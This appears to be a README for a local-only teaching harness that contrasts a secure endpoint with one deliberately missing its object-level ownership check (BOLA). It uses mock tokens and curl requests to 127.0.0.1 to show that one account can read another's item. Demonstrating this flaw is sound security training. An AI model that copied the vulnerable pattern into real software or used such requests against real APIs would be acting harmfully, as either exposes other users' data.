# Local BOLA authorization PoC harness

A minimal, local-only manual proof-of-concept template for broken object-level authorization (BOLA). It uses only the Python standard library and seeded mock accounts; there are no real credentials, hosts, endpoints, or target-system calls.

## Files

- `server.py` — the local HTTP server and seeded mock data.
- `run.sh` — starts the server.
- `README.md` — this reproduction guide.

## Seeded mock authorization state

- Bearer token `token-owner-a` represents account A and owns item `1`.
- Bearer token `token-user-b` represents account B and owns no relevant item.
- Item `1` is the protected paid-work resource.

## Run

```sh
./run.sh
```

The server listens on `http://127.0.0.1:18080` only.

## Reproduce

### Secure endpoint: `/secure/item/{id}`

Authorized control — token A requests its own item and correctly receives `200`:

```sh
curl -sS -i -H 'Authorization: Bearer token-owner-a' http://127.0.0.1:18080/secure/item/1
```

Expected response:

```http
HTTP/1.0 200 OK
Content-Type: application/json

{"id":"1","owner":"account-a","title":"Mock paid work","content":"protected paid-work payload"}
```

Unauthorized request — token B requests account A's item and correctly receives `403`:

```sh
curl -sS -i -H 'Authorization: Bearer token-user-b' http://127.0.0.1:18080/secure/item/1
```

Expected response:

```http
HTTP/1.0 403 Forbidden
Content-Type: application/json

{"error":"item belongs to another account"}
```

### Vulnerable endpoint: `/vulnerable/item/{id}`

Authorized control — token A requests its own item and receives `200`:

```sh
curl -sS -i -H 'Authorization: Bearer token-owner-a' http://127.0.0.1:18080/vulnerable/item/1
```

Expected response:

```http
HTTP/1.0 200 OK
Content-Type: application/json

{"id":"1","owner":"account-a","title":"Mock paid work","content":"protected paid-work payload"}
```

Unauthorized request — token B requests account A's item but incorrectly receives `200` because the endpoint omits the object-level ownership check. This is the BOLA pattern:

```sh
curl -sS -i -H 'Authorization: Bearer token-user-b' http://127.0.0.1:18080/vulnerable/item/1
```

Expected response:

```http
HTTP/1.0 200 OK
Content-Type: application/json

{"id":"1","owner":"account-a","title":"Mock paid work","content":"protected paid-work payload"}
```
